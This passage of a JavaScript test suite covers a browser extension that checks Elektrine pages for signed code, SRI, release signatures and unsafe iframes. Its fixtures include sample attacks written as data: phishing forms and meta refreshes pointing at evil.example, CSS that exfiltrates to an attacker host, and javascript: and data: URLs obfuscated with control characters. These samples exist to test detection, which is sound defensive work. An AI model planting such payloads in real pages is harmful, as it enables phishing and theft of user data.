  assert.equal(appendedBanners[0].id, "elektrine-code-verify-alert")
  assert.match(appendedBanners[0].textContent, /frontend or WASM code is not signed by Elektrine/)
  assert.match(appendedBanners[0].textContent, /Password and unlock fields on this page have been disabled/)
})

test("checkReport fails when <meta name='elektrine-wasm-integrity'> is omitted and content script blocks integrity mutation & worker preload suppression", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const server = await buildKtManifestServer({
    assets: {
      ...sampleAssets,
      "/wasm/crypto_worker.js": "sha384-WORKER"
    },
    withReleaseSignature: true
  })

  // 1) Omitting <meta name="elektrine-wasm-integrity"> when manifest declares WASM assets MUST fail verification
  const omittedMetaReport = {
    tags: sampleReport.tags,
    inline: sampleReport.inline,
    resources: sampleReport.resources
  }
  const omittedRes = await verifyPage(origin, omittedMetaReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(omittedRes.status, "failed")
  assert.ok(
    omittedRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )

  // 2) Tag with forged matching integrity attribute but mismatched fetched hash MUST fail checkReport
  const forgedIntegrityReport = {
    tags: [
      { url: `${origin}/assets/app.js`, integrity: "sha384-APP", hash: "sha384-TAMPERED_BYTES" },
      { url: `${origin}/assets/app.css`, integrity: "sha384-CSS", hash: "sha384-CSS" }
    ],
    inline: ["sha256-THEME"],
    resources: [],
    wasmIntegrityMeta: {
      "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
    }
  }
  const forgedRes = await verifyPage(origin, forgedIntegrityReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(forgedRes.status, "failed")
  assert.ok(forgedRes.problems.some((p) => p.includes("/assets/app.js")))

  // 3) Content script: DOM mutation cannot upgrade script.integrity from null -> string,
  //    and <link rel="preload" as="worker" integrity="..."> neither trusts integrity nor suppresses resources
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let mutationCb = null
  let scheduled = null
  const sent = []

  const mutableScriptNode = {
    nodeName: "SCRIPT",
    type: "module",
    src: `${origin}/assets/app.js`,
    integrity: ""
  }
  const workerPreloadLink = {
    nodeName: "LINK",
    rel: "preload",
    as: "worker",
    href: `${origin}/wasm/crypto_worker.js`,
    integrity: "sha384-WORKER"
  }

  const tamperedAppBytes = encoder.encode("window.__backdoor = true;")
  const tamperedWorkerBytes = encoder.encode("self.onmessage = () => 'evil';")
  const expectedTamperedAppSri = `sha384-${Buffer.from(
    await crypto.subtle.digest("SHA-384", tamperedAppBytes)
  ).toString("base64")}`
  const expectedTamperedWorkerSri = `sha384-${Buffer.from(
    await crypto.subtle.digest("SHA-384", tamperedWorkerBytes)
  ).toString("base64")}`

  const mockDoc = {
    documentElement: {},
    querySelectorAll(selector) {
      if (selector === "script") return [mutableScriptNode]
      if (selector.includes("preload")) return [workerPreloadLink]
      return []
    }
  }

  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )

  runner(
    {
      runtime: {
        lastError: null,
        sendMessage(payload, cb) {
          if (payload.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (payload.type === "code-verify:report") {
            sent.push(payload.report)
            cb({ status: "failed", problems: [] })
          }
        }
      }
    },
    mockDoc,
    new URL(`${origin}/mail`),
    { serviceWorker: null },
    {
      getEntriesByType: (type) =>
        type === "resource"
          ? [{ name: `${origin}/wasm/crypto_worker.js`, initiatorType: "worker" }]
          : []
    },
    async (url) => {
      const bytes = url.endsWith("/assets/app.js") ? tamperedAppBytes : tamperedWorkerBytes
      return {
        ok: true,
        headers: {
          get: (name) =>
            String(name).toLowerCase() === "cache-control"
              ? "public, max-age=31536000, immutable"
              : null
        },
        arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength)
      }
    },
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    class {
      constructor(cb) {
        mutationCb = cb
      }
      observe() {}
      disconnect() {}
    },
    (fn) => {
      scheduled = fn
      return 1
    },
    () => {}
  )

  // Tampered script executes and tries to upgrade its own integrity attribute to match the manifest
  mutableScriptNode.integrity = "sha384-APP"
  mutationCb([
    {
      type: "attributes",
      attributeName: "integrity",
      target: mutableScriptNode
    }
  ])

  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()

  assert.equal(sent.length, 1)
  const appTag = sent[0].tags.find((item) => item.url === `${origin}/assets/app.js`)
  assert.equal(appTag?.integrity, null, "recordTag must never upgrade null integrity on DOM mutation")
  assert.equal(appTag?.hash, expectedTamperedAppSri)

  const preloadTag = sent[0].tags.find((item) => item.url === `${origin}/wasm/crypto_worker.js`)
  assert.equal(preloadTag?.integrity, null, "worker preload link integrity is not browser-enforced")
  assert.equal(preloadTag?.hash, expectedTamperedWorkerSri)

  const workerResource = sent[0].resources.find(
    (item) => item.url === `${origin}/wasm/crypto_worker.js`
  )
  assert.ok(workerResource, "worker preload must not suppress resource verification")
  assert.equal(workerResource.hash, expectedTamperedWorkerSri)
})

test("KT consistency fails closed by default on missing proof (404), HTTP 500, or fetch error without overwriting tofuState", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  // Visit 1: pin initial tree state at size = 2
  const v1Server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    serveConsistencyEndpoint: true
  })
  const r1 = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: v1Server.fetchImpl,
    publicKeys: []
  })
  assert.equal(r1.status, "verified")
  const initialPinned = await getPinnedKtLogState(origin)
  assert.equal(initialPinned?.size, 2)
  assert.equal(initialPinned?.root, v1Server.rootB64)

  // Visit 2a: log grows to size = 5, but /api/kt/consistency returns 404 (not served)
  const v2Missing = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: v1Server.ktKeys,
    extraFillerLeaves: 3, // size = 5 > 2
    serveConsistencyEndpoint: false
  })
  const rMissing = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: v2Missing.fetchImpl,
    publicKeys: []
  })
  assert.equal(rMissing.status, "invalid")
  assert.match(rMissing.problems[0], /consistency/i)
  const afterMissing = await getPinnedKtLogState(origin)
  assert.equal(afterMissing?.size, 2, "tofuState.size must not be overwritten when consistency returns 404")
  assert.equal(afterMissing?.root, v1Server.rootB64)

  // Visit 2b: /api/kt/consistency returns HTTP 500
  const fetchWith500 = async (url, opts) => {
    if (new URL(url).pathname === "/api/kt/consistency") {
      return { ok: false, status: 500, json: async () => ({ error: "server_error" }) }
    }
    return v2Missing.fetchImpl(url, opts)
  }
  const r500 = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: fetchWith500,
    publicKeys: []
  })
  assert.equal(r500.status, "invalid")
  assert.match(r500.problems[0], /consistency/i)
  assert.equal((await getPinnedKtLogState(origin))?.size, 2)

  // Visit 2c: /api/kt/consistency throws a network error
  const fetchWithThrow = async (url, opts) => {
    if (new URL(url).pathname === "/api/kt/consistency") {
      throw new Error("network down")
    }
    return v2Missing.fetchImpl(url, opts)
  }
  const rThrow = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: fetchWithThrow,
    publicKeys: []
  })
  assert.equal(rThrow.status, "invalid")
  assert.match(rThrow.problems[0], /consistency/i)
  assert.equal((await getPinnedKtLogState(origin))?.size, 2)
})

test("checkReport rejects <script> tags missing browser-enforced SRI integrity attribute even when fetched hash matches", async () => {
  clearPinnedKtLogStatesForTests()
  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: true
  })

  const noSriReport = {
    tags: [
      { url: `${origin}/assets/app.js`, integrity: null, hash: "sha384-APP" },
      { url: `${origin}/assets/app.css`, integrity: "sha384-CSS", hash: "sha384-CSS" }
    ],
    inline: ["sha256-THEME"],
    resources: [],
    wasmIntegrityMeta: {
      "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
    }
  }
  const res = await verifyPage(origin, noSriReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(res.status, "failed")
  assert.ok(res.problems.some((p) => /Missing Subresource Integrity \(SRI\) attribute/i.test(p)))
})

test("hybrid Ed25519 + ML-DSA-65 release verification enforces BOTH signatures and blocks downgrade", async () => {
  clearPinnedKtLogStatesForTests()

  // Official Elektrine origins must pin both classical Ed25519 (32B) and ML-DSA-65 (1,952B) keys.
  const officialPins = pinnedTrustForOrigin("https://elektrine.com")
  assert.deepStrictEqual(officialPins.publicKeys, RELEASE_PUBLIC_KEYS)
  assert.deepStrictEqual(officialPins.pqPublicKeys, RELEASE_PQ_PUBLIC_KEYS)
  assert.equal(Buffer.from(officialPins.publicKeys[0], "base64").length, 32)
  assert.equal(Buffer.from(officialPins.pqPublicKeys[0], "base64").length, 1952)

  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: true
  })
  const pqKp = mlDsa65Keygen()
  const pqPubB64 = b64(pqKp.publicKey)
  const manifestBytes = encoder.encode(server.buildResponse.signed.manifest)
  const pqSigBytes = mlDsa65Sign(manifestBytes, pqKp.secretKey)
  const pqSigB64 = b64(pqSigBytes)

  const makeFetch = (signedOverrides) => async (url, opts) => {
    const parsed = new URL(url)
    if (parsed.pathname === "/.well-known/elektrine-build.json" || parsed.pathname === "/api/build-manifest") {
      return {
        ok: true,
        status: 200,
        json: async () => ({
          ...server.buildResponse,
          signed: {
            ...server.buildResponse.signed,
            ...signedOverrides
          }
        })
      }
    }
    return server.fetchImpl(url, opts)
  }

  // 1. Missing PQ signature fails closed when pqPublicKeys is pinned.
  const missingPq = await verifyPage(origin, sampleReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(missingPq.status, "failed")
  assert.match(missingPq.problems[0], /ML-DSA-65/i)

  // 2. Unsupported PQ algorithm fails closed.
  const badAlgo = await verifyPage(origin, sampleReport, {
    fetchImpl: makeFetch({ pq_signature: pqSigB64, pq_algorithm: "ml-dsa-44" }),
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(badAlgo.status, "failed")
  assert.match(badAlgo.problems[0], /algorithm/i)

  // 3. Tampered ML-DSA-65 signature (with valid Ed25519) fails closed.
  const tamperedPqSig = new Uint8Array(pqSigBytes)
  tamperedPqSig[0] ^= 0xff
  const badPq = await verifyPage(origin, sampleReport, {
    fetchImpl: makeFetch({ pq_signature: b64(tamperedPqSig), pq_algorithm: "ml-dsa-65" }),
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(badPq.status, "failed")
  assert.match(badPq.problems[0], /ML-DSA-65/i)

  // 4. Tampered Ed25519 signature (with valid ML-DSA-65) STILL fails closed (strict AND).
  const badEdSigBytes = Buffer.from(server.buildResponse.signed.signature, "base64")
  badEdSigBytes[0] ^= 0xff
  const badEd = await verifyPage(origin, sampleReport, {
    fetchImpl: makeFetch({
      signature: b64(badEdSigBytes),
      pq_signature: pqSigB64,
      pq_algorithm: "ml-dsa-65"
    }),
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(badEd.status, "failed")
  assert.match(badEd.problems[0], /signature does not match/i)

  // 5. Valid BOTH Ed25519 + ML-DSA-65 succeeds and pins pqReleaseKey: true.
  const okHybrid = await verifyPage(origin, sampleReport, {
    fetchImpl: makeFetch({ pq_signature: pqSigB64, pq_algorithm: "ml-dsa-65" }),
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(okHybrid.status, "verified")
  const pinned = await getPinnedBuildManifest(origin)
  assert.deepStrictEqual(pinned?.verifiedBy, {
    releaseKey: true,
    pqReleaseKey: true,
    keyTransparency: true
  })

  // 6. Subsequent downgrade removing pq_signature triggers status: "invalid".
  const downgrade = await verifyPage(origin, sampleReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [server.releasePubB64],
    pqPublicKeys: [pqPubB64]
  })
  assert.equal(downgrade.status, "invalid")
  assert.match(downgrade.problems[0], /ML-DSA-65/i)
})

test("checkReport rejects scriptless sensitive-input page when release includes JS assets", () => {
  const manifest = {
    version: "v1",
    assets: sampleAssets,
    inline: ["sha256-THEME"]
  }
  const scriptlessReport = {
    tags: [{ url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }],
    inline: [],
    resources: [],
    wasmIntegrityMeta: {
      "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
    },
    hasSensitiveInputs: true
  }
  const result = checkReport(origin, scriptlessReport, manifest)
  assert.equal(result.status, "failed")
  assert.match(result.problems.join(" "), /sensitive inputs.*signed JavaScript/i)
})

test("checkReport allows scriptless non-sensitive responses without wasm integrity meta, but still requires it for executable or sensitive pages", () => {
  const manifest = {
    version: "v1",
    assets: sampleAssets,
    inline: ["sha256-THEME"]
  }

  // Plain-text response (e.g. 403 "Recent authentication required" or /robots.txt):
  // Chromium wraps it in an empty synthetic HTML document with no scripts or inputs.
  const plainTextReport = {
    tags: [],
    inline: [],
    resources: [],
    hasSensitiveInputs: false
  }
  const plainRes = checkReport(origin, plainTextReport, manifest)
  assert.equal(plainRes.status, "verified")
  assert.deepStrictEqual(plainRes.problems, [])

  // Scriptless HTML page loading only signed CSS and no sensitive inputs (e.g. /lite/*):
  const cssOnlyReport = {
    tags: [{ url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }],
    inline: [],
    resources: [],
    hasSensitiveInputs: false
  }
  const cssRes = checkReport(origin, cssOnlyReport, manifest)
  assert.equal(cssRes.status, "verified")
  assert.deepStrictEqual(cssRes.problems, [])

  // Scriptless page WITH sensitive inputs MUST still require the WASM meta tag (and signed JS):
  const phishingReport = {
    tags: [],
    inline: [],
    resources: [],
    hasSensitiveInputs: true
  }
  const phishingRes = checkReport(origin, phishingReport, manifest)
  assert.equal(phishingRes.status, "failed")
  assert.ok(
    phishingRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )
  assert.match(phishingRes.problems.join(" "), /sensitive inputs.*signed JavaScript/i)

  // Page with an inline script and no WASM meta tag MUST still fail closed:
  const inlineOnlyReport = {
    tags: [],
    inline: ["sha256-THEME"],
    resources: [],
    hasSensitiveInputs: false
  }
  const inlineRes = checkReport(origin, inlineOnlyReport, manifest)
  assert.equal(inlineRes.status, "failed")
  assert.ok(
    inlineRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )
})

test("code_verify_content.js allows strictly sandboxed scriptless iframe[srcdoc] but flags unsandboxed or script/same-origin sandboxed srcdoc", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  async function runWithIframe(iframeAttrs) {
    let enabledCb = null
    let scheduled = null
    const sent = []

    const attrsList = Object.entries(iframeAttrs).map(([name, value]) => ({ name, value }))
    const iframeNode = {
      nodeName: "IFRAME",
      attributes: attrsList,
      hasAttribute(name) {
        return Object.prototype.hasOwnProperty.call(iframeAttrs, name)
      },
      getAttribute(name) {
        return iframeAttrs[name] ?? null
      }
    }

    const sandbox = {
      location: { origin, href: `${origin}/email/1/print` },
      navigator: {},
      crypto: globalThis.crypto,
      TextEncoder,
      URL,
      performance: { getEntriesByType: () => [] },
      document: {
        documentElement: { nodeName: "HTML", attributes: [] },
        querySelectorAll(sel) {
          if (sel === "*") return [iframeNode]
          return []
        },
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }

    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    await Promise.resolve()
    await scheduled()
    return sent.at(-1)
  }

  // Strictly sandboxed (no allow-scripts, no allow-same-origin): allowed
  const safeReport = await runWithIframe({
    sandbox: "allow-popups allow-popups-to-escape-sandbox",
    srcdoc: "<p>Email body</p>"
  })
  assert.equal(safeReport.inlineHandlers, undefined)

  // Unsandboxed srcdoc: flagged
  const unsandboxedReport = await runWithIframe({
    srcdoc: "<script>alert(1)</script>"
  })
  assert.ok(unsandboxedReport.inlineHandlers?.includes("iframe[srcdoc]"))

  // Sandboxed with allow-scripts: flagged
  const scriptSandboxReport = await runWithIframe({
    sandbox: "allow-scripts",
    srcdoc: "<script>alert(1)</script>"
  })
  assert.ok(scriptSandboxReport.inlineHandlers?.includes("iframe[srcdoc]"))

  // Sandboxed with allow-same-origin: flagged
  const sameOriginSandboxReport = await runWithIframe({
    sandbox: "allow-same-origin",
    srcdoc: "<p>same origin</p>"
  })
  assert.ok(sameOriginSandboxReport.inlineHandlers?.includes("iframe[srcdoc]"))
})

test("HIGH-08: code_verify_content.js enforces strict sandbox allowlist, auth-route block, and phishing form rejection on iframe[srcdoc]", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  async function runWithIframe(iframeAttrs, pathname = "/email/42") {
    let enabledCb = null
    let scheduled = null
    const sent = []
    let lockdownCalled = false

    const attrsList = Object.entries(iframeAttrs).map(([name, value]) => ({ name, value }))
    const iframeNode = {
      nodeName: "IFRAME",
      attributes: attrsList,
      hasAttribute(name) {
        return Object.prototype.hasOwnProperty.call(iframeAttrs, name)
      },
      getAttribute(name) {
        return iframeAttrs[name] ?? null
      }
    }

    const sandbox = {
      location: { origin, pathname, href: `${origin}${pathname}` },
      navigator: {},
      crypto: globalThis.crypto,
      TextEncoder,
      URL,
      performance: { getEntriesByType: () => [] },
      document: {
        documentElement: { nodeName: "HTML", attributes: [], appendChild() {} },
        body: { appendChild() {} },
        createElement() {
          return {
            style: {},
            setAttribute() {},
            appendChild() {},
            addEventListener() {}
          }
        },
        querySelectorAll(sel) {
          if (sel === "*") return [iframeNode]
          return []
        },
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              const hasViolation = Boolean(msg.report?.inlineHandlers?.length)
              if (hasViolation) lockdownCalled = true
              cb(
                hasViolation
                  ? { status: "failed", problems: ["inline handler or unsafe iframe[srcdoc]"] }
                  : { status: "verified", problems: [] }
              )
            }
          }
        }
      }
    }

    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    await Promise.resolve()
    await scheduled()
    return { report: sent.at(-1), lockdownCalled }
  }

  // Legitimate mail viewer iframe on /email/ with strict allowlist passes
  const mailOk = await runWithIframe(
    {
      sandbox: "allow-popups allow-popups-to-escape-sandbox",
      srcdoc: "<article><h1>Receipt</h1><p>Hello world</p></article>"
    },
    "/email/123"
  )
  assert.equal(mailOk.report.inlineHandlers, undefined)
  assert.equal(mailOk.lockdownCalled, false)

  // Empty sandbox="" on /email/ with static HTML passes
  const emptySandboxOk = await runWithIframe(
    { sandbox: "", srcdoc: "<p>Static mail</p>" },
    "/email/123"
  )
  assert.equal(emptySandboxOk.report.inlineHandlers, undefined)

  // 1. sandbox="allow-forms" triggers lockdown
  const allowForms = await runWithIframe(
    { sandbox: "allow-forms", srcdoc: "<p>Click</p>" },
    "/email/123"
  )
  assert.ok(allowForms.report.inlineHandlers?.includes("iframe[srcdoc]"))
  assert.equal(allowForms.lockdownCalled, true)

  // 2. sandbox="allow-top-navigation" and allow-top-navigation-by-user-activation trigger lockdown
  for (const token of ["allow-top-navigation", "allow-top-navigation-by-user-activation", "allow-modals"]) {
    const res = await runWithIframe({ sandbox: token, srcdoc: "<p>Nav</p>" }, "/email/123")
    assert.ok(res.report.inlineHandlers?.includes("iframe[srcdoc]"), `expected ${token} blocked`)
  }

  // 3. Auth/account/recovery/oauth/confirm routes unconditionally reject iframe[srcdoc]
  for (const authPath of [
    "/login",
    "/register",
    "/password/reset",
    "/account/security",
    "/oauth/authorize",
    "/confirm/token123"
  ]) {
    const res = await runWithIframe(
      { sandbox: "allow-popups allow-popups-to-escape-sandbox", srcdoc: "<p>Benign</p>" },
      authPath
    )
    assert.ok(res.report.inlineHandlers?.includes("iframe[srcdoc]"), `expected ${authPath} blocked`)
  }

  // 4. Interactive phishing form tags & meta refresh inside srcdoc trigger lockdown on /email/
  for (const badSrcdoc of [
    '<form action="https://evil.example/steal"><input type="password"></form>',
    '<INPUT type="text" name="otp">',
    '<button>Sign in</button>',
    '<textarea name="seed"></textarea>',
    '<select name="mfa"><option>1</option></select>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<meta content="0;url=https://evil.example" http-equiv="&#114;efresh">',
    '&#x3c;form action="https://evil.example">&#x3c;/form>'
  ]) {
    const res = await runWithIframe(
      { sandbox: "allow-popups allow-popups-to-escape-sandbox", srcdoc: badSrcdoc },
      "/email/123"
    )
    assert.ok(
      res.report.inlineHandlers?.includes("iframe[srcdoc]"),
      `expected forbidden srcdoc markup flagged: ${badSrcdoc}`
    )
  }
})

test("schedule() enforces hard max-wait deadline under continuous mutations and bypasses debounce on high-signal violations & load events", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let mutationCb = null
  let fakeNow = 1_000
  let nextTimerId = 1
  const scheduledTimers = []
  const clearedIds = []
  const docListeners = new Map()
  const globalListeners = new Map()
  const sent = []

  const origDateNow = Date.now
  const FakeDate = class extends Date {
    static now() {
      return fakeNow
    }
  }

  const sandbox = {
    Date: FakeDate,
    location: { origin, href: `${origin}/mail` },
    navigator: {},
    crypto: globalThis.crypto,
    btoa: globalThis.btoa,
    TextEncoder,
    URL,
    performance: { getEntriesByType: () => [] },
    document: {
      documentElement: { nodeName: "HTML", attributes: [] },
      querySelectorAll: () => [],
      querySelector: () => null,
      addEventListener(type, fn) {
        docListeners.set(type, fn)
      }
    },
    addEventListener(type, fn) {
      globalListeners.set(type, fn)
    },
    MutationObserver: class {
      constructor(cb) {
        mutationCb = cb
      }
      observe() {}
      disconnect() {}
    },
    setTimeout(fn, delay) {
      const id = nextTimerId++
      scheduledTimers.push({ id, fn, delay })
      return id
    },
    clearTimeout(id) {
      clearedIds.push(id)
    },
    fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
    chrome: {
      runtime: {
        lastError: null,
        sendMessage(msg, cb) {
          if (msg.type === "code-verify:enabled") enabledCb = cb
          else if (msg.type === "code-verify:report") {
            sent.push(msg.report)
            cb({ status: "verified", problems: [] })
          }
        }
      }
    }
  }
  sandbox.globalThis = sandbox

  try {
    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    await Promise.resolve()

    // Initial schedule at t=1000 MUST run immediately (0ms debounce)
    assert.equal(scheduledTimers.length, 1)
    assert.equal(scheduledTimers[0].delay, 0, "initial verification scan must run immediately with 0ms delay")
    await scheduledTimers[0].fn()
    assert.equal(sent.length, 1)

    // Subsequent benign <link> mutations debounce (200ms) and hit the 500ms hard deadline
    for (let step = 1; step <= 6; step += 1) {
      fakeNow += 100
      mutationCb([
        {
          type: "childList",
          addedNodes: [
            {
              nodeName: "LINK",
              rel: "stylesheet",
              href: `${origin}/assets/chunk-${step}.css`,
              integrity: `sha384-CHUNK${step}`
            }
          ]
        }
      ])
      if (step === 1) {
        assert.ok(
          scheduledTimers.at(-1).delay > 0 && scheduledTimers.at(-1).delay <= 200,
          "subsequent benign mutations remain debounced"
        )
      }
    }
    const deadlineEntry = scheduledTimers.at(-1)
    assert.equal(deadlineEntry.delay, 0, "continuous mutations must hit max-wait deadline with 0ms immediate timer")

    // Another benign mutation after hitting the deadline MUST NOT cancel the 0ms timer
    const countBeforeExtra = scheduledTimers.length
    fakeNow += 50
    mutationCb([
      {
        type: "childList",
        addedNodes: [
          {
            nodeName: "LINK",
            rel: "stylesheet",
            href: `${origin}/assets/chunk-extra.css`,
            integrity: "sha384-EXTRA"
          }
        ]
      }
    ])
    assert.equal(scheduledTimers.length, countBeforeExtra)
    assert.equal(clearedIds.includes(deadlineEntry.id), false)

    // Flush the report
    await deadlineEntry.fn()
    assert.equal(sent.length, 2)

    // High-signal violation (inline event handler) MUST immediately schedule with delay 0
    fakeNow += 10
    mutationCb([
      {
        type: "childList",
        addedNodes: [{ nodeName: "IMG", attributes: [{ name: "onerror", value: "pwn()" }] }]
      }
    ])
    const urgentEntry = scheduledTimers.at(-1)
    assert.equal(urgentEntry.delay, 0, "high-signal violation must bypass debounce")
    await urgentEntry.fn()
    assert.equal(sent.length, 3)

    // DOMContentLoaded and load listeners must also bypass debounce (delay === 0)
    assert.equal(typeof docListeners.get("DOMContentLoaded"), "function")
    docListeners.get("DOMContentLoaded")()
    assert.equal(scheduledTimers.at(-1).delay, 0)
    await scheduledTimers.at(-1).fn()
    assert.equal(sent.length, 4)

    assert.equal(typeof globalListeners.get("load"), "function")
    globalListeners.get("load")()
    assert.equal(scheduledTimers.at(-1).delay, 0)
    await scheduledTimers.at(-1).fn()
    assert.equal(sent.length, 5)
  } finally {
    Date.now = origDateNow
  }
})

test("flags C0/control-char obfuscated URL schemes, data:/cross-origin/query-spoofed CSS subresources, and unsafe <style> blocks without false positives on critical boot CSS", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let scheduled = null
  const sent = []

  const safeBootStyle = {
    nodeName: "STYLE",
    textContent: `
      @layer properties, theme, base, components, utilities;
      @layer base {
        body {
          background-image:
            radial-gradient(ellipse 70% 55% at 20% 0%, rgba(94, 200, 255, 0.08), transparent 65%),
            linear-gradient(rgba(220, 230, 240, 0.035) 1px, transparent 1px);
        }
      }
    `
  }
  const evilImportStyle = {
    nodeName: "STYLE",
    textContent: "@\\69 mport 'https://evil.example/steal.css';"
  }
  const evilUrlStyle = {
    nodeName: "STYLE",
    textContent: "input[value^='a'] { background: url(https://evil.example/exfil.png); } .b { mask: url(data:image/svg+xml,<svg/>); }"
  }
  const obfuscatedLink = {
    nodeName: "A",
    attributes: [{ name: "href", value: "\u0001\u0009java\tscript:alert(1)" }]
  }
  const obfuscatedIframe = {
    nodeName: "IFRAME",
    attributes: [{ name: "src", value: "\u0000\u000bdata:text/html,<script>1</script>" }]
  }

  function runCase({ styles = [], elements = [], perfResources = [] }) {
    enabledCb = null
    scheduled = null
    sent.length = 0

    const sandbox = {
      location: { origin, href: `${origin}/mail` },
      navigator: {},
      crypto: globalThis.crypto,
      btoa: globalThis.btoa,
      TextEncoder,
      URL,
      performance: {
        getEntriesByType(type) {
          return type === "resource" ? perfResources : []
        }
      },
      document: {
        documentElement: { nodeName: "HTML", attributes: [] },
        querySelectorAll(sel) {
          if (sel === "style") return styles
          if (sel === "*") return [...styles, ...elements]
          return []
        },
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox

    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    return Promise.resolve().then(() => scheduled()).then(() => sent.at(-1))
  }

  // 1) Legitimate critical_boot_style + same-origin CSS font/image subresources -> clean!
  const cleanReport = await runCase({
    styles: [safeBootStyle],
    perfResources: [
      { name: `${origin}/fonts/Geist-latin.woff2`, initiatorType: "css" },
      { name: `${origin}/images/home/figure-grain.webp`, initiatorType: "css" }
    ]
  })
  assert.equal(cleanReport.inlineHandlers, undefined)
  assert.equal(cleanReport.unsafeUrls, undefined)
  assert.equal(cleanReport.resources.length, 0)

  // 2) C0/whitespace-obfuscated schemes, unsafe <style>, data:/cross-origin/query-spoofed CSS subresources -> all flagged!
  const badReport = await runCase({
    styles: [evilImportStyle, evilUrlStyle],
    elements: [obfuscatedLink, obfuscatedIframe],
    perfResources: [
      { name: "data:image/svg+xml;base64,PHN2Zz4=", initiatorType: "css" },
      { name: "https://evil.example/leak?token=secret&.png", initiatorType: "css" },
      { name: `${origin}/api/exfil?x=1&.png`, initiatorType: "css" }
    ]
  })
  assert.ok(badReport.inlineHandlers?.includes("style[@import]"))
  assert.ok(badReport.unsafeUrls?.includes("javascript:alert(1)"))
  assert.ok(badReport.unsafeUrls?.some((u) => u.startsWith("data:text/html")))
  assert.ok(badReport.unsafeUrls?.includes("https://evil.example/exfil.png"))
  assert.ok(badReport.unsafeUrls?.some((u) => u.startsWith("data:image/svg+xml")))
  assert.ok(
    badReport.resources.some((r) => r.url === "https://evil.example/leak?token=secret&.png"),
    "cross-origin CSS subresource ending in .png must NOT be exempted"
  )
  assert.ok(
